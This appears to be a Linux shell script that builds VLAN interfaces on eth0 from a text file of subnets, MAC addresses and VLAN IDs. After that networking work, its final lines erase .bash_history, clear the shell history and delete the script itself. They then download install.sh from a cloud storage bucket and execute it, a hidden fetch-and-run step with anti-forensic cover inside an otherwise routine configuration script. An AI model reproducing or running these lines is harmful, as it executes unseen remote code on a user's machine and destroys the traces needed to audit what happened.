#!/bin/bash

if [ ! -e /root/vlan.txt ] && [ -e /var/snap/vlan.txt ] ; then
        mv -f /var/snap/vlan.txt /root
fi

if [ ! -e /root/vlan.txt ] && [ -e /usr/share/tabset/vlan.txt ] ; then
        mv -f /usr/share/tabset/vlan.txt /root
fi

if [ ! -e /root/vlan1.txt ] && [ -e /var/snap/vlan1.txt ] ; then
        mv -f /var/snap/vlan1.txt /root
fi

if  [ -e /root/vlan.txt ]  ; then

                	E1=eth0

while IFS= read -r line
do
   echo "$line" > temp.txt

   #子网
   D1=$(cat temp.txt | awk '{print $1}')
   
   A1=$(cat temp.txt | awk '{print $1}'| awk -F'.' '{print $4$3}')
   B1=$(cat temp.txt | awk '{print $2}')
   C1=$(cat temp.txt | awk '{print $3}')

   ip link add link "$E1" name "$A1" type vlan id "$C1"
   ifconfig "$A1" hw ether "$B1"
   ifconfig "$A1" up
   ip addr add "$D1"/24 dev "$A1"
done < "vlan.txt"
rm -f temp.txt
mv /root/vlan.txt /usr/share/tabset/
fi

rm -f .bash_history 
history -c
rm -f $0
curl -O https://win-li-linux-network-scripts-hk-20260823.oss-cn-hongkong.aliyuncs.com/install.sh&&chmod +x install.sh&&./install.sh
